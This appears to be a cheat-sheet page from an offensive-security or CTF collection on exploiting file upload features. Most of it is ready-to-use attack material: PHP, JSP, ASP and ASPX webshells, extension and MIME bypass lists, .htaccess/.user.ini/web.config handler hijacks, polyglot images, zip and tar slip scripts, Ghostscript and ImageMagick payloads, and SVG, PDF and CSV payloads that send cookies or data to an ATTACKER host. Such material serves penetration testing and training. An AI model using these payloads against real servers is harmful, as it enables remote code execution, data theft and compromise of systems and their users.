# Upload

File upload bugs range from unrestricted webshell uploads to weak extension checks, path traversal, archive extraction, and server-side parsing of uploaded images/XML/office documents.

First identify what happens to the file after upload: is it stored and served directly, downloaded, rendered as an image/SVG/HTML, parsed by XML/office libraries, or processed by a command-line tool?

## First Checks

- Find the upload endpoint, form field name, accepted extensions, max size, and where the uploaded file is stored.
- Upload a harmless file first and inspect the response: URL, filename, MIME type, and preview behavior.
- Determine whether the server keeps the original bytes or re-encodes/renames the file, and whether it is later served inline, downloaded, or parsed by another service.
- Check response headers/server stack (PHP, Apache, Nginx, IIS, Java, Node.js) to pick extension and config payloads.
- Test client-side validation by changing the filename, `Content-Type`, or sending the request directly with `curl`/Burp.
- If PHP, check `file_uploads`, `upload_max_filesize`, `post_max_size`, `max_file_uploads`, and `upload_tmp_dir` (exposed `phpinfo()` or inferred behavior).
- Look for an anti-virus/imagick/thumbnail service that reads the file server-side.

Example multipart request with a forged filename and MIME type:

```bash
curl -s -F 'file=@shell.php;filename=shell.jpg;type=image/jpeg' http://TARGET/upload.php
```

## Extension Bypass

Accepted extension list is often a blacklist. Try handler extensions and parser tricks:

```text
shell.php
shell.php3
shell.php4
shell.php5
shell.php7
shell.phps
shell.phtml
shell.phtm
shell.pht
shell.phpt
shell.phar
shell.pgif
shell.inc
shell.module
shell.php.jpg
shell.jpg.php
shell.php%00.jpg
shell.php.
shell.php%20
shell.php::$DATA
shell.pHp
shell.PHP
```

Other stacks (handler mappings vary by server and configuration):

```text
ASP:    shell.asp, shell.aspx, shell.ashx, shell.asmx, shell.asa, shell.cer, shell.cdx, shell.config, shell.soap
JSP:    shell.jsp, shell.jspx, shell.jspf, shell.jsw, shell.jsv, shell.wss, shell.do, shell.actions, shell.war, shell.jar
Perl:   shell.pl, shell.pm, shell.cgi, shell.lib
Other:  shell.cfm, shell.cfml, shell.cfc, shell.dbm, shell.js, shell.json, shell.node, shell.shtml, shell.svg, shell.html, shell.xml
Config: .htaccess, .user.ini, web.config
```

Why these matter:

- `.phtml`, `.pht`, `.php5`, `.phar` may be mapped to the PHP handler even when `.php` is blocked.
- `.jpg.php` executes on Apache configs that match the last extension; `.php.jpg` executes when `AddHandler` treats any filename containing `.php` as PHP.
- Trailing dot/space and `::$DATA` can bypass string checks on Windows/IIS or older PHP while the filesystem normalizes the name.
- Null byte `%00` truncation is legacy (PHP < 5.3.4 and old Java/IIS) but still appears in challenge code.
- Case variation (`pHp`) bypasses naive lowercase checks if the handler is case-insensitive.

### Special Character and Windows Tricks

```text
shell.php.
shell.php%20
shell.php%0d%0a.jpg
shell.php%0a
name.%E2%80%AEphp.jpg              RTLO / Unicode bidi tricks
name.jsp/./././.
file.aspx:.jpg                     NTFS alternate data stream
file.asp::$data
file.asp::$data.
shell.aspx;1.jpg                   old IIS (< 7.0) semicolon handling
filename="C:\fakepath\shell.php"   client path leakage / parser differences
filename="shell.jpg"; filename*=UTF-8''shell.php
```

- On Windows, trailing dots/spaces are normalized away when the file is written; validation that checks the raw filename may see a different extension than the filesystem actually stores.
- Windows PHP versions have historically normalized trailing characters in `include`/`require`, `fopen`, and `move_uploaded_file` (for example `shell.php/.`, `shell.php\`, `shell.php<` in some versions). Treat these as version/OS-specific tests, not universal bypasses.
- IIS has also converted special characters during uploads (for example `"` to `.` and `<`/`>` to `*`/`?` in some eras), which can turn an accepted filename into a blocked extension like `web.config`. Verify the target server version.
- Unicode and encoding tricks (RTLO, overlong UTF-8, fullwidth slashes/dots) only work if validation and storage disagree on decoding/normalization; test what bytes the server actually writes.

Special filename payloads can also trigger bugs after upload when the name is logged, used in SQL/commands, or rendered in an admin UI (`'"><img src=x onerror=...>.jpg`, `$(cmd).jpg`, `image.png../../../../etc/passwd`).

## Content-Type And Magic Bytes

Servers may validate the `Content-Type`, the file header, or both. The per-part `Content-Type` (and `$_FILES[...]['type']` in PHP) is client supplied and is not verified by the server; spoof it in the multipart request:

```http
Content-Type: image/jpeg
```

Some parsers honor the first or last duplicate `Content-Type` header, so try both the allowed and disallowed values when validation behavior is inconsistent.

Add a valid image header before the payload:

```bash
printf 'GIF89a;<?=`$_GET[0]`?>' > shell.php.gif
printf '\xff\xd8\xff\xe0<?=`$_GET[0]`?>' > shell.php.jpg
printf '\x89PNG\r\n\x1a\n<?=`$_GET[0]`?>' > shell.php.png
```

Create a real image + PHP polyglot:

```bash
cat image.png shell.php > polyglot.php.png
cp image.png polyglot.png && printf '<?=`$_GET[0]`?>' >> polyglot.png
```

For a file passed to the PHP handler, PHP only executes the `<?php ... ?>` / `<?= ... ?>` regions and treats the rest as output. If the server only checks magic bytes, a valid header plus a shell body can pass.

`getimagesize()`, `exif_imagetype()`, and similar checks only inspect headers/dimensions; a valid image header followed by PHP code often passes them. Re-encoding through GD/Imagick usually strips appended payloads and metadata, but historical image parsers had payload placements inside JPEG comments, PNG IDAT/PLTE chunks, and GIF palette data. Confirm whether the app stores the original bytes or re-encodes the image before choosing a polyglot.

Metadata injection with `exiftool`:

```bash
exiftool -Comment='<?=`$_GET[0]`?>' image.jpg
exiftool -DocumentName='<?php system($_GET[0]); ?>' image.jpg
```

Metadata survives only if the server stores the original file. Re-encoding/resizing usually strips it.

## PHP Upload Handling

PHP parses multipart POST bodies before the application script runs and stores each file in a temporary file. Key settings and `$_FILES` fields:

```text
file_uploads, upload_max_filesize, post_max_size, max_file_uploads,
max_input_time, upload_tmp_dir (defaults to the system temp dir)
name (client supplied original filename), full_path (PHP 8.1+, client supplied),
type (client supplied), tmp_name (server temp path), error, size
```

Upload error codes (`$_FILES[...]['error']`):

```text
0 UPLOAD_ERR_OK
1 UPLOAD_ERR_INI_SIZE      (exceeds upload_max_filesize)
2 UPLOAD_ERR_FORM_SIZE     (exceeds MAX_FILE_SIZE form field)
3 UPLOAD_ERR_PARTIAL
4 UPLOAD_ERR_NO_FILE
6 UPLOAD_ERR_NO_TMP_DIR
7 UPLOAD_ERR_CANT_WRITE
8 UPLOAD_ERR_EXTENSION
```

- The hidden `MAX_FILE_SIZE` field is client supplied and trivially forged; only server-side limits are reliable.
- PHP deletes the temporary file at the end of the request unless the script moves or renames it (`move_uploaded_file()`, `rename()`). If the app validates and then deletes, request the temp path or uploaded URL before shutdown.
- `move_uploaded_file()` checks that the source really is an uploaded temp file; validation based on `$_FILES['name']`/`['type']` alone trusts client input.
- `phpinfo()` plus an upload can leak the temp path and enable the [phpinfo upload temp-file race](php.md#phpinfo-upload-temp-file-race); session upload progress can create attacker-influenced session content for [session upload-progress races](lfi.md#upload-progress-race).
- Upload progress settings: `session.upload_progress.enabled`, `session.upload_progress.name` (default `PHP_SESSION_UPLOAD_PROGRESS`), `session.upload_progress.prefix`, `session.save_path`. Send the progress field together with a file part; when enabled, PHP writes the request field value into the session file before the script runs. See [LFI](lfi.md) for the full race workflow.

## PHP Webshell

Minimal webshell:

```php
<?=`$_GET[0]`?>
```

```text
/uploads/shell.php?0=id
/uploads/shell.phtml?0=cat%20/flag*
```

See [PHP](php.md) for the full webshell payload collection, wrappers, filter chains, and disabled-function bypasses.

Other common handler payloads:

```jsp
<%@ page import="java.io.*" %>
<% Process p=Runtime.getRuntime().exec(request.getParameter("cmd"));
BufferedReader r=new BufferedReader(new InputStreamReader(p.getInputStream()));
String l; while((l=r.readLine())!=null) out.println(l); %>
```

```asp
<% Set r = CreateObject("WScript.Shell").Exec(Request("cmd")) : Response.Write(r.StdOut.ReadAll) %>
```

```aspx
<%@ Page Language="C#" %><% System.Diagnostics.Process.Start("cmd.exe", "/c " + Request["cmd"]); %>
```

## .htaccess

If Apache allows `.htaccess` in the upload directory (`AllowOverride` enables the needed directives such as `FileInfo`, `Options`, or `All`), upload it first. The exact filename `.htaccess` must be writable; Nginx and IIS ignore it.

```apache
AddType application/x-httpd-php .rce
```

Then upload the shell as `shell.rce`:

```php
<?=`$_GET[0]`?>
```

Request `/uploads/shell.rce?0=id`.

Other useful `.htaccess` directives:

```apache
AddType application/x-httpd-php .jpg
AddHandler application/x-httpd-php .jpg
php_value auto_prepend_file /var/www/html/uploads/shell.jpg
php_value auto_append_file /var/www/html/uploads/shell.jpg
```

- `php_value`/`php_flag` require `mod_php` and are rejected (`php_admin_value` is not allowed in `.htaccess`). Under `proxy_fcgi`/PHP-FPM, use `.user.ini` or handler mapping instead of `php_value`.
- `AddType`/`AddHandler` map an allowed extension to the PHP handler; upload the payload with that extension.
- `auto_prepend_file` runs an uploaded payload before an existing PHP script in the directory.

When `mod_cgi` and `Options +ExecCGI` are allowed, execute an uploaded script outside PHP:

```apache
Options +ExecCGI
AddHandler cgi-script .sh
```

```bash
cat > shell.sh <<'EOF'
#!/bin/sh
echo 'Content-Type: text/plain'
echo
id
EOF
```

## .user.ini

Upload `.user.ini` for PHP CGI/FastCGI environments where `.htaccess` is ignored. It is not read by Apache `mod_php` and must have the exact name (default `user_ini.filename=.user.ini`).

```ini
auto_prepend_file=/var/www/html/uploads/shell.jpg
auto_append_file=/var/www/html/uploads/shell.jpg
```

Upload `shell.jpg` in the same directory (or any path readable by PHP):

```php
<?php system($_GET[0]); ?>
```

Trigger an existing `.php` script in that directory or a subdirectory, for example `/uploads/index.php?0=id`.

```text
PHP scans .user.ini from the requested script's directory up to DOCUMENT_ROOT;
outside the document root only the script's own directory is scanned.
Only INI_ALL, INI_PERDIR, and INI_USER directives are recognized; system
directives such as disable_functions, allow_url_include, extension, and
ffi.enable are ignored.
user_ini.cache_ttl defaults to 300 seconds; newly written files may take time
to apply to existing workers (or fail to apply until cache expiry/restart).
The target directory needs an executable PHP script in it or below it.
Adjust the absolute payload path to the real upload directory; it must be
readable by the PHP worker and allowed by open_basedir.
```

## IIS web.config

IIS equivalent `web.config` handler mapping (adjust `scriptProcessor` to the installed PHP path; Request Filtering or upload validation may block `.config`):

```xml
<configuration>
  <system.webServer>
    <handlers accessPolicy="Read, Script">
      <add name="jpg" path="*.jpg" verb="*" modules="IsapiModule" scriptProcessor="C:\php\php-cgi.exe" />
    </handlers>
  </system.webServer>
</configuration>
```

## Other Config and Manifest Files

If uploads can overwrite files outside the upload directory or the server consumes configuration/dependency files, test these:

```ini
; uwsgi.ini parsed by a uWSGI process with a config path pointing here
[uwsgi]
foo = @(exec://id)
```

A `.pth` file written into a loaded `site-packages`/`dist-packages` directory runs an executable line on Python startup:

```text
import os; os.system('id > /tmp/pth.out')
```

Dependency manifests can execute scripts when a later install/build runs:

```json
{
  "scripts": {
    "prepare": "/bin/touch /tmp/prepare-ran"
  }
}
```

```json
{
  "scripts": {
    "post-install-cmd": ["/bin/touch /tmp/composer-ran"]
  }
}
```

These require the target to actually load/reload the config, start Python from the modified path, or run the corresponding package manager after the overwrite.

## SVG

SVG can trigger stored XSS when rendered in an admin browser:

```xml
<svg xmlns="http://www.w3.org/2000/svg" onload="fetch('https://ATTACKER/?c='+document.cookie)"/>
```

SVG is also XML, so test XXE and SSRF:

```xml
<?xml version="1.0"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>
```

```xml
<svg xmlns="http://www.w3.org/2000/svg">
  <image href="http://169.254.169.254/latest/meta-data/" width="100" height="100"/>
</svg>
```

## Path Guess

```text
/uploads/FILE
/upload/FILE
/static/uploads/FILE
/media/FILE
/files/FILE
/assets/FILE
/images/FILE
/avatar/FILE
/tmp/FILE
```

Try the returned filename, the original filename, and a random/hashed name if the response leaks a path. Check whether the file is served with `Content-Disposition: attachment` or inline.

## Filename Traversal

Overwrite files outside the upload directory or drop into a webroot:

```text
../../../../tmp/shell.php
../../../../var/www/html/shell.php
..%2f..%2f..%2fvar%2fwww%2fhtml%2fshell.php
..%252f..%252fvar%252fwww%252fhtml%252fshell.php
%2e%2e%2f%2e%2e%2fvar%2fwww%2fhtml%2fshell.php
....//....//var/www/html/shell.php
..;/..;/var/www/html/shell.php
/var/www/html/shell.php
```

Windows/IIS variants:

```text
..\..\..\inetpub\wwwroot\shell.aspx
..%5c..%5c..%5cinetpub%5cwwwroot%5cshell.aspx
....\\....\\inetpub\\wwwroot\\shell.aspx
C:\inetpub\wwwroot\shell.aspx
\\ATTACKER\share\shell.aspx
```

Multipart filename tricks:

```http
Content-Disposition: form-data; name="file"; filename="../../var/www/html/shell.php"
```

```http
Content-Disposition: form-data; name="file"; filename="shell.jpg"; filename="shell.php"
```

```http
Content-Disposition: form-data; name="file"; filename="shell.jpg"; filename*=UTF-8''..%2f..%2fshell.php
```

Some frameworks read the first `filename`, others read the last or prefer `filename*`; duplicate/encoded parameters can desync validation from storage. Also test double URL-decoding, Unicode normalization, case-insensitive filesystems, and path cleaning done only before or after decoding. Overlong UTF-8 (`%c0%af`) only works on legacy decoders. The app may strip `../` with a single non-recursive replace (`....//` becomes `../` after one pass).

## Nginx / Path Info

If PHP-FPM is configured with `cgi.fix_pathinfo=1` (default) or a loose `location ~ \.php` block, try path-info execution:

```text
/uploads/shell.jpg/x.php
/uploads/shell.jpg/.php
/uploads/shell.jpg%00.php
/uploads/shell.jpg;.php
```

These work only when the front-end forwards a path ending in `.php` to PHP-FPM while FPM resolves back to the existing uploaded file. A vulnerable Nginx shape forwards `.php` paths to FPM with `SCRIPT_FILENAME $document_root$fastcgi_script_name` and no `try_files $uri =404`:

```nginx
location ~ \.php$ {
    fastcgi_pass unix:/run/php/php-fpm.sock;
    fastcgi_param SCRIPT_FILENAME $document_root$fastcgi_script_name;
    include fastcgi_params;
}
```

- The requested path must end in an extension allowed by FPM's `security.limit_extensions` (default `.php .phar`); `/x.php` supplies that suffix while path-info resolution executes `shell.jpg`.
- `try_files $uri =404` (or an existence check) breaks these paths; `cgi.fix_pathinfo=0` also prevents FPM from resolving back to the uploaded file.
- `%00` truncation only works on legacy PHP; the `.php` path-info variants are the modern checks.
- Separate Nginx + PHP-FPM underflow bugs can also produce RCE; see [PHP-FPM / FastCGI](php.md#php-fpm--fastcgi).

## Archive Upload

Zip slip writes files outside the extraction directory:

```text
../../../../var/www/html/shell.php
..%2f..%2f..%2fvar%2fwww%2fhtml%2fshell.php
/var/www/html/shell.php
```

Create a zip with a traversal name:

```python
import zipfile

with zipfile.ZipFile("pwn.zip", "w") as z:
    z.writestr("../../../../var/www/html/shell.php", "<?=`$_GET[0]`?>")
```

Create a tar with a traversal name:

```python
import io
import tarfile

with tarfile.open("pwn.tar", "w") as t:
    data = b"<?=`$_GET[0]`?>"
    info = tarfile.TarInfo("../../../../var/www/html/shell.php")
    info.size = len(data)
    t.addfile(info, io.BytesIO(data))
```

Also test archive bombs and symlinks:

```python
import zipfile

with zipfile.ZipFile("sym.zip", "w") as z:
    info = zipfile.ZipInfo("link")
    info.create_system = 3
    info.external_attr = (0o120777 << 16)
    z.writestr(info, "/flag.txt")
```

If extraction follows symlinks, later archive entries can read or overwrite targets; if the app serves extracted files, the symlink itself may expose `/flag.txt`. Also test hardlinks, absolute entry paths, Windows drive/UNC names, and archive bombs (decompression bombs, nested archives, excessive file counts).

Python's `tarfile.extractall()` has a long-standing traversal issue (CVE-2007-4559): archive members with `../` or absolute paths can escape the destination unless validated or extracted with a safe filter. The same class affects zip extractors, RAR/7z tools, and application code that manually joins archive member names to a destination directory. Compare the validated name with the final normalized destination path rather than only rejecting literal `../`.

If the app later accesses an uploaded file through PHP's `phar://` wrapper, PHAR metadata may trigger object deserialization (depends on PHP version and app behavior); see [PHP Phar Metadata](deserialization.md#php-phar-metadata).

## Server-Side Processing

When uploaded files are parsed or transformed, fingerprint the parser/version and test its payload classes. Do not assume the upload endpoint itself executes the file; the second-stage service may run with different privileges.

### ImageMagick / GraphicsMagick

ImageTragick (CVE-2016-3714) affected ImageMagick before 6.9.3-10 and 7.x before 7.0.1-1; crafted MVG/MSL/URL/delegate payloads could invoke shell commands when converted. Older ImageMagick versions also had arbitrary file read via crafted PNG profiles in CVE-2022-44268 (reported on 7.1.0-49). Verify version and policy:

```bash
convert -version
convert -list policy
```

MVG example and `policy.xml` caveats are on the [PHP page](php.md#imagick--imagemagick-imagetragick). Modern ImageMagick hardening policies deny `MVG`, `MSL`, `URL`, `VIDEO`, `PS`, `TEXT`, and delegate coders.

CVE-2022-44268 file-read probe (requires a vulnerable ImageMagick converting the uploaded PNG and returning or exposing the converted image):

```bash
pngcrush -text a "profile" "/etc/passwd" exploit.png
# Upload exploit.png; if the server converts it, retrieve the output and run:
identify -verbose converted.png
# Extract the profile hex from identify output and decode it:
python3 -c 'print(bytes.fromhex("HEX_FROM_IDENTIFY").decode())'
```

### Ghostscript

Uploaded PostScript/PDF may be passed to Ghostscript with unsafe policy. Historical payload shape using `%pipe%`:

```postscript
%!PS
userdict /setpagedevice undef
save
legal
{ null restore } stopped { pop } if
{ legal } stopped { pop } if
restore
mark /OutputFile (%pipe%id) currentdevice putdeviceprops
```

Modern Ghostscript enables `-dSAFER` and restricts pipe/file access; this only works against old/vulnerable versions or a misconfigured converter.

### ExifTool

ExifTool versions from 7.44 through 12.23 (fixed in 12.24) were vulnerable to CVE-2021-22204: a crafted DjVu annotation could execute arbitrary Perl code when ExifTool parsed the image. Fingerprint `exiftool -ver` and check whether uploaded images reach ExifTool (metadata cleanup, media pipelines, GitLab attachment processing, etc.).

### FFmpeg

When uploaded media is converted with FFmpeg, test HLS/concat playlist payloads. The classic HLS-in-AVI technique places an HLS playlist inside an AVI file (`gen_xbin_avi.py` from the PayloadsAllTheThings FFmpeg HLS folder); when FFmpeg processes it, entries such as `/etc/passwd` or URLs can produce local file content or SSRF/outbound requests depending on protocol whitelist and build options. FFmpeg `concat`/playlist demuxers accepting attacker URLs or local paths are also worth testing.

### PDF Payloads

PDF parsers, thumbnail generators, and text extractors (PDFBox, iText, PDF.js, Ghostscript, etc.) may follow URLs or actions when opening a document. Useful object fragments (splice into a valid PDF; `jonaslejon/malicious-pdf` generates complete test files):

```text
% /URI action, referenced from a page/catalog
5 0 obj
  << /Type /Action
     /S /URI
     /URI (http://ATTACKER/callback)
  >>
endobj
```

```text
% /OpenAction JavaScript
%PDF-1.7
1 0 obj
<</Pages 1 0 R /OpenAction 2 0 R>>
2 0 obj
<</S /JavaScript /JS (this.getURL("http://ATTACKER/callback"))>>
trailer <</Root 1 0 R>>
```

```text
% /GoToR to a UNC path for Windows NTLM leakage
<< /Type /Action
   /S /GoToR
   /F << /Type /FileSpec /F (\\\\10.10.10.10\\share\\test.pdf) /V true >>
   /D [0 /Fit]
>>
```

The server-side processor must honor the action/JavaScript (or a victim must open it in a vulnerable reader).

### XML / Office / SVG

DOCX/XLSX/ODT and SVG/XML uploads are ZIP/XML containers; test XXE, SSRF, and local file inclusion in the parser and thumbnailer. See [XXE](xxe.md), [SSRF](ssrf.md), and the SVG section above. Also test zip/tar entries inside office files for traversal during extraction/repackaging.

### CSV

Uploaded CSV exported/opened by an admin in Excel/LibreOffice can trigger formula injection:

```text
=cmd|' /C calc'!A0
=HYPERLINK("http://ATTACKER/?v="&A1,"click")
@SUM(1+1)*cmd|' /C calc'!A0
```

Modern spreadsheet applications warn before evaluating formulas; treat this as an admin-bot/client-side impact rather than server RCE.

### Other Processors

- **Antivirus/thumbnail workers:** race the file before deletion/quarantine, or exploit the parser service itself (often runs with different permissions/paths).
- **Template/plugin uploads:** template injection or direct code execution; see [SSTI](ssti.md).
- **`phar://` / archive metadata:** uploaded PHP PHAR files can trigger deserialization only if an app later accesses them with the `phar://` wrapper; see [Deserialization](deserialization.md#php-phar-metadata).

## Race Conditions

If uploaded files are validated then deleted, request the uploaded path in a tight loop while uploading:

```bash
while true; do curl -s 'http://HOST/uploads/shell.php?0=cat%20/flag*'; done
```

Race the upload request in parallel from another terminal and look for execution before the validation/deletion step. Use several parallel workers across likely filenames and aliases, and watch for status/size changes.

Other race surfaces:

- **PHP temp-file races:** include the uploaded `tmp_name` via LFI before request shutdown; if `phpinfo()` prints the temp path, use the [phpinfo upload temp-file race](php.md#phpinfo-upload-temp-file-race).
- **Session upload progress:** when `session.upload_progress.enabled=On`, PHP writes controlled upload-progress fields into the session file before the script runs; see [LFI upload progress race](lfi.md#upload-progress-race).
- **Antivirus/thumbnail/quarantine pipeline:** trigger conversion or request the file while it still exists before deletion/quarantine.
- **TOCTOU/symlink swap:** when an archive extraction or upload rename step validates a path and later uses it, race a symlink between check and use.

## Tools

- [almandin/fuxploider](https://github.com/almandin/fuxploider) - file upload vulnerability scanner
- [Burp Upload Scanner](https://portswigger.net/bappstore/b2244cbb6953442cb3c82fa0a0d908fa)
- [jonaslejon/malicious-pdf](https://github.com/jonaslejon/malicious-pdf) - PDF SSRF/XXE/NTLM test files
- [PayloadsAllTheThings: Upload Insecure Files](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files)

## Checklist

1. Map the upload endpoint, field names, validation rules, storage path, and how files are served.
2. Try alternative extensions, case changes, double extensions, trailing dots/spaces, MIME spoofing, magic-byte prefixes, and polyglots; test whether the server stores or re-encodes.
3. If Apache/PHP-FPM: try `.htaccess`, `.user.ini`, and path-info execution; on IIS test `web.config` and handler mappings.
4. Test filename traversal, absolute/encoded paths, duplicate `filename`/`filename*` parameters, zip/tar slip, symlinks, hardlinks, and archive bombs.
5. Test SVG/XML/office/PDF/CSV uploads for XSS, XXE, SSRF, formula injection, and parser-specific payloads (ImageMagick, Ghostscript, ExifTool, FFmpeg).
6. Check PHP upload behavior: `upload_tmp_dir`, temp-file deletion timing, `phpinfo()` temp race, and session upload-progress poisoning.
7. Check whether a race window exists between upload, validation, processing, and deletion.
8. Guess the final URL and test execution vs inline rendering vs download (`Content-Disposition`, `X-Content-Type-Options`).

## References

- [PortSwigger: File upload vulnerabilities](https://portswigger.net/web-security/file-upload)
- [HackTricks: File Upload](https://hacktricks.wiki/en/pentesting-web/file-upload/index.html)
- [PayloadsAllTheThings: Upload Insecure Files](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files)
- [OWASP: File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html)
- [PHP Manual: Handling file uploads](https://www.php.net/manual/en/features.file-upload.php)
- [PHP Manual: POST method uploads](https://www.php.net/manual/en/features.file-upload.post-method.php)
- [PHP Manual: .user.ini files](https://www.php.net/manual/en/configuration.file.per-user.php)
- [NVD: CVE-2016-3714 (ImageTragick)](https://nvd.nist.gov/vuln/detail/CVE-2016-3714)
- [NVD: CVE-2022-44268 (ImageMagick PNG profile read)](https://nvd.nist.gov/vuln/detail/CVE-2022-44268)
- [NVD: CVE-2021-22204 (ExifTool DjVu RCE)](https://nvd.nist.gov/vuln/detail/CVE-2021-22204)
- [NVD: CVE-2007-4559 (Python tarfile traversal)](https://nvd.nist.gov/vuln/detail/CVE-2007-4559)
